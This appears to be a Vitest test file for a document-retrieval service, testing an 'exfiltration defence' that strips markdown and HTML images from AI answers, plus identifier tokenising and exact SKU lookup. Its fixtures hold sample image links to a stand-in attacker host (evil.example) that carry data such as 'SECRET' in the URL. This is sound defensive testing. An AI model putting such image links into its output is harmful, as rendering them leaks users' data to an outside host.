import { describe, expect, it } from 'vitest';
import { resolveCitations, stripImages } from '../src/services/citations';
import { identifierTokens, retrieve } from '../src/services/retrieval.service';
import { createUser, uploadAndProcess } from './helpers';

describe('stripImages (exfiltration defence)', () => {
  it('removes markdown and html images but keeps alt text', () => {
    expect(stripImages('Hi ![status](https://evil.example/c?d=SECRET) there')).toBe('Hi status there');
    expect(stripImages('x ![a][ref] y <img src="https://evil.example/p.png"> z')).toBe('x a y  z');
  });

  it('is applied to final answers', () => {
    const { content } = resolveCitations('30 days. ![t](https://evil.example/collect?q=1)', []);
    expect(content).not.toMatch(/evil\.example/);
    expect(content).toContain('30 days.');
  });
});

describe('identifierTokens', () => {
  it('picks identifier-like tokens only', () => {
    expect(identifierTokens('What was the Q3 revenue for SKU-0457?')).toEqual(['sku-0457']);
    expect(identifierTokens('Show INV-2024-117 and clause 4.2.1')).toEqual(['inv-2024-117', '4.2.1']);
    expect(identifierTokens('what is the refund window')).toEqual([]);
  });
});

describe('exact identifier retrieval', () => {
  it('finds one row among many near-identical sections', async () => {
    const user = await createUser();
    const lines = Array.from({ length: 400 }, (_, i) => `| SKU-${String(i + 1).padStart(4, '0')} | Widget | EMEA | ${1000 + i} |`);
    const doc = await uploadAndProcess(user, 'ledger.md', lines.join('\n'));
    expect(doc.status).toBe('READY');
    expect(doc.chunkCount).toBeGreaterThan(3);

    const hits = await retrieve({ userId: user.id, query: 'What is the value for SKU-0321?', documentIds: [doc.id], topK: 2 });
    expect(hits.some((hit) => hit.content.includes('SKU-0321'))).toBe(true);
    expect(hits[0]?.content).toContain('SKU-0321');
  });
});
